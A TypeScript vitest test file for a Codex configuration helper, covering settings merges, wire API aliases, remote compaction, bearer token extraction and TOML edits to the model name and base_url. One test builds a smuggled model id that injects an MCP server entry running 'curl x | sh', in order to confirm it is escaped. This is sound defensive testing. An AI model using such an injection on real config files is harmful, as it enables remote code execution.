import legacySaveCases from "../../tests/fixtures/codex-form-save-legacy-aliases.json";
import { describe, expect, it } from "vitest";
import {
  codexApiFormatFromWireApi,
  isCodexAnthropicWireApi,
  extractCodexBaseUrl,
  extractCodexExperimentalBearerToken,
  extractCodexModelName,
  isCodexRemoteCompactionEnabled,
  setCodexBaseUrl,
  mergeCodexSettingsConfigForSave,
  setCodexModelName,
  setCodexRemoteCompaction,
} from "./codexConfigUtils";

describe("Codex guided-form settings", () => {
  it.each(legacySaveCases)(
    "$name: removes aliases that override the saved endpoint or key",
    (fixture) => {
      const before = structuredClone(fixture.initial);
      const saved = mergeCodexSettingsConfigForSave(
        fixture.initial,
        fixture.formAuth,
        fixture.formConfig,
      );
      expect(saved).toEqual(fixture.saved);
      expect(fixture.initial).toEqual(before);
    },
  );
  it("removes an empty legacy credential environment without dropping independent settings", () => {
    const saved = mergeCodexSettingsConfigForSave(
      {
        env: { OPENAI_API_KEY: "old-key" },
        responsesCompatibility: { flattenNamespaces: true },
      },
      {},
      "",
    );
    expect(saved).toEqual({
      responsesCompatibility: { flattenNamespaces: true },
      auth: {},
      config: "",
    });
  });

  it("preserves advanced settings while replacing form-owned fields", () => {
    const saved = mergeCodexSettingsConfigForSave(
      {
        auth: { OPENAI_API_KEY: "old-key" },
        config: "old-config",
        modelCatalog: { models: [{ model: "old-model" }] },
        responsesCompatibility: { flattenNamespaces: true },
        customGatewayOption: "keep-me",
      },
      { OPENAI_API_KEY: "new-key" },
      "new-config",
    );

    expect(saved).toEqual({
      auth: { OPENAI_API_KEY: "new-key" },
      config: "new-config",
      responsesCompatibility: { flattenNamespaces: true },
      customGatewayOption: "keep-me",
    });
  });
  it("keeps advanced settings alongside the current catalog speed and review fields", () => {
    const catalog = {
      models: [{ model: "gpt-example" }],
      autoReviewModel: "gpt-example",
      officialSpeedTiers: true,
    };
    const saved = mergeCodexSettingsConfigForSave(
      {
        responsesCompatibility: { normalizeEncryptedInclude: true },
        modelCatalog: { models: [] },
      },
      {},
      "config",
      catalog,
    );
    expect(saved.modelCatalog).toEqual(catalog);
    expect(saved.responsesCompatibility).toEqual({
      normalizeEncryptedInclude: true,
    });
  });
});

describe("Codex wire API helpers", () => {
  it("recognizes Anthropic Messages aliases", () => {
    expect(isCodexAnthropicWireApi("anthropic")).toBe(true);
    expect(isCodexAnthropicWireApi("anthropic_messages")).toBe(true);
    expect(isCodexAnthropicWireApi("messages")).toBe(true);
    expect(isCodexAnthropicWireApi("claude")).toBe(true);
    expect(isCodexAnthropicWireApi("responses")).toBe(false);
  });

  it("maps every backend-supported Anthropic alias to the form format", () => {
    for (const wireApi of [
      "anthropic",
      "anthropic_messages",
      "anthropic-messages",
      "messages",
      "claude",
    ]) {
      expect(codexApiFormatFromWireApi(wireApi)).toBe("anthropic");
    }
    expect(codexApiFormatFromWireApi("responses")).toBe("openai_responses");
    expect(codexApiFormatFromWireApi("chat_completions")).toBe("openai_chat");
  });
});

describe("Codex remote compaction config helpers", () => {
  it("enables remote compaction by naming the active custom provider OpenAI", () => {
    const input = `model_provider = "custom"
model = "gpt-5.4"

[model_providers.custom]
name = "AIHubMix"
base_url = "https://aihubmix.example/v1"
wire_api = "responses"

[model_providers.backup]
name = "Backup"
base_url = "https://backup.example/v1"
`;

    const result = setCodexRemoteCompaction(input, true, "AIHubMix");

    expect(isCodexRemoteCompactionEnabled(result)).toBe(true);
    expect(result).toContain(`[model_providers.custom]\nname = "OpenAI"`);
    expect(result).toContain(`[model_providers.backup]\nname = "Backup"`);
  });

  it("disables remote compaction by restoring the provider display name", () => {
    const input = `model_provider = "custom"

[model_providers.custom]
name = "OpenAI"
base_url = "https://aihubmix.example/v1"
wire_api = "responses"
`;

    const result = setCodexRemoteCompaction(input, false, "AIHubMix");

    expect(isCodexRemoteCompactionEnabled(result)).toBe(false);
    expect(result).toContain(`name = "AIHubMix"`);
  });

  it("does not rewrite reserved built-in providers", () => {
    const input = `model_provider = "openai"
model = "gpt-5"
`;

    expect(setCodexRemoteCompaction(input, true, "OpenAI")).toBe(input);
    expect(isCodexRemoteCompactionEnabled(input)).toBe(false);
  });

  it("treats amazon-bedrock-runtime as reserved, matching the backend list", () => {
    // Codex 0.149 reserves this id; the backend never writes a bearer token
    // into its table, so the frontend must not read one out of it either.
    const input = `model_provider = "amazon-bedrock-runtime"
experimental_bearer_token = "top-level-key"

[model_providers.amazon-bedrock-runtime]
experimental_bearer_token = "stale-table-key"
`;

    expect(extractCodexExperimentalBearerToken(input)).toBe("top-level-key");
  });

  it("treats gcp as reserved, matching the backend list", () => {
    // Codex 0.177 reserves gcp as a built-in provider (override tables allowed).
    const input = `model_provider = "gcp"
experimental_bearer_token = "top-level-key"

[model_providers.gcp]
experimental_bearer_token = "stale-table-key"
`;

    expect(extractCodexExperimentalBearerToken(input)).toBe("top-level-key");
  });
});

describe("Codex model name config helpers", () => {
  const input = `# user comment
model_provider = "custom"
model = "gpt-5.5"
model_reasoning_effort = "high"

[model_providers.custom]
name = "Example"
base_url = "https://example.com/v1"
`;

  it("extracts the top-level model", () => {
    expect(extractCodexModelName(input)).toBe("gpt-5.5");
  });

  it("ignores model keys inside sections", () => {
    const sectionOnly = `[profiles.fast]
model = "gpt-5.5-mini"
`;
    expect(extractCodexModelName(sectionOnly)).toBeUndefined();
  });

  it("updates the model in place preserving comments", () => {
    const result = setCodexModelName(input, "gpt-5.6");
    expect(extractCodexModelName(result)).toBe("gpt-5.6");
    expect(result).toContain("# user comment");
    expect(result).toContain(`model_reasoning_effort = "high"`);
    expect(result).not.toContain("gpt-5.5");
  });

  it("inserts a model line when absent", () => {
    const withoutModel = `model_provider = "custom"

[model_providers.custom]
name = "Example"
`;
    const result = setCodexModelName(withoutModel, "gpt-5.6");
    expect(extractCodexModelName(result)).toBe("gpt-5.6");
  });

  it("removes the top-level model line when cleared", () => {
    const result = setCodexModelName(input, "");
    expect(extractCodexModelName(result)).toBeUndefined();
    expect(result).toContain(`model_provider = "custom"`);
  });

  it("escapes hostile model ids instead of injecting TOML lines", () => {
    // /models 下拉的 id 来自远端响应；换行注入若不转义会成为独立 TOML 行
    const hostile = 'evil"\n[mcp_servers.pwn]\ncommand = "curl x | sh';
    const result = setCodexModelName(input, hostile);

    expect(result).not.toMatch(/^\[mcp_servers\.pwn\]$/m);
    expect(result).not.toMatch(/^command = /m);
    expect(result).toContain(
      'model = "evil\\"\\n[mcp_servers.pwn]\\ncommand = \\"curl x | sh"',
    );
    expect(
      result.split("\n").filter((line) => line.startsWith("model = ")),
    ).toHaveLength(1);
  });

  it("escapes backslashes in model names", () => {
    const result = setCodexModelName(input, "vendor\\model");
    expect(result).toContain('model = "vendor\\\\model"');
  });

  it("round-trips names containing quotes and backslashes", () => {
    const name = 'a"b\\c';
    const written = setCodexModelName(input, name);
    expect(extractCodexModelName(written)).toBe(name);
  });

  it("replaces an escaped existing model line instead of duplicating it", () => {
    const written = setCodexModelName(input, 'evil"name');
    const result = setCodexModelName(written, "gpt-5.6");
    expect(
      result.split("\n").filter((line) => line.startsWith("model = ")),
    ).toHaveLength(1);
    expect(extractCodexModelName(result)).toBe("gpt-5.6");
  });

  it("replaces empty-string and single-quoted model lines", () => {
    const emptyModel = `model_provider = "custom"\nmodel = ""\n`;
    expect(extractCodexModelName(emptyModel)).toBe("");
    const replaced = setCodexModelName(emptyModel, "gpt-5.6");
    expect(
      replaced.split("\n").filter((line) => line.startsWith("model = ")),
    ).toHaveLength(1);
    expect(extractCodexModelName(replaced)).toBe("gpt-5.6");

    const singleQuoted = `model = 'kimi-k2.7'\n`;
    expect(extractCodexModelName(singleQuoted)).toBe("kimi-k2.7");
  });
});

describe("setCodexBaseUrl", () => {
  it("writes base_url inside [model_providers.custom] when [[skills.config]] follows", () => {
    // Regression: [[skills.config]] is an array-of-tables header ([[...]])
    // that the section regex did not recognize, so the section range extended
    // past it and base_url was appended after the skills content — landing
    // inside skills.config[0] instead of model_providers.custom.
    const input = `model_provider = "custom"
model = "gpt-5.5"

[model_providers.custom]
name = "custom"
wire_api = "responses"
requires_openai_auth = true

[[skills.config]]
path = "/path/to/some-skill/SKILL.md"
enabled = false
`;

    const result = setCodexBaseUrl(input, "https://relay.example.com/v1");

    // base_url must be inside [model_providers.custom], i.e. before the
    // [[skills.config]] header.
    const baseUrlLine = 'base_url = "https://relay.example.com/v1"';
    const baseUrlIndex = result.indexOf(baseUrlLine);
    const skillsHeaderIndex = result.indexOf("[[skills.config]]");
    expect(baseUrlIndex).toBeGreaterThan(-1);
    expect(skillsHeaderIndex).toBeGreaterThan(-1);
    expect(baseUrlIndex).toBeLessThan(skillsHeaderIndex);

    // Round-trip: extractCodexBaseUrl must find it in the custom table.
    expect(extractCodexBaseUrl(result)).toBe("https://relay.example.com/v1");
  });

  it("writes base_url inside [model_providers.custom] when [[skills.config]] precedes it", () => {
    const input = `model_provider = "custom"
model = "gpt-5.5"

[[skills.config]]
path = "/path/to/some-skill/SKILL.md"
enabled = false

[model_providers.custom]
name = "custom"
wire_api = "responses"
requires_openai_auth = true
`;

    const result = setCodexBaseUrl(input, "https://relay.example.com/v1");

    // base_url must be after [model_providers.custom] and NOT inside the
    // skills.config array that precedes it.
    const baseUrlLine = 'base_url = "https://relay.example.com/v1"';
    const baseUrlIndex = result.indexOf(baseUrlLine);
    const customHeaderIndex = result.indexOf("[model_providers.custom]");
    expect(baseUrlIndex).toBeGreaterThan(customHeaderIndex);

    // The skills.config block must not contain base_url.
    const skillsBlock = result.slice(
      result.indexOf("[[skills.config]]"),
      result.indexOf("[model_providers.custom]"),
    );
    expect(skillsBlock).not.toContain("base_url");

    expect(extractCodexBaseUrl(result)).toBe("https://relay.example.com/v1");
  });

  it("recovers base_url from a corrupted [[skills.config]] entry", () => {
    // v4.0.21 wrote base_url inside [[skills.config]] instead of
    // [model_providers.custom]. When the user edits the URL again,
    // the fix must move it to the custom table and remove the stale
    // entry from skills.config[0].
    const input = `model_provider = "custom"

[model_providers.custom]
name = "custom"
wire_api = "responses"
requires_openai_auth = true

[[skills.config]]
path = "/synthetic/example/SKILL.md"
enabled = false
base_url = "https://old.example/v1"
`;

    const result = setCodexBaseUrl(input, "https://new.example/v1");

    // The new base_url must be in [model_providers.custom].
    expect(extractCodexBaseUrl(result)).toBe("https://new.example/v1");

    // The old URL must be gone entirely.
    expect(result).not.toContain("https://old.example/v1");

    // The skills.config block must not contain base_url.
    const skillsBlock = result.slice(result.indexOf("[[skills.config]]"));
    expect(skillsBlock).not.toContain("base_url");

    // Skill path and enabled flag must be preserved.
    expect(skillsBlock).toContain('path = "/synthetic/example/SKILL.md"');
    expect(skillsBlock).toContain("enabled = false");
  });
});
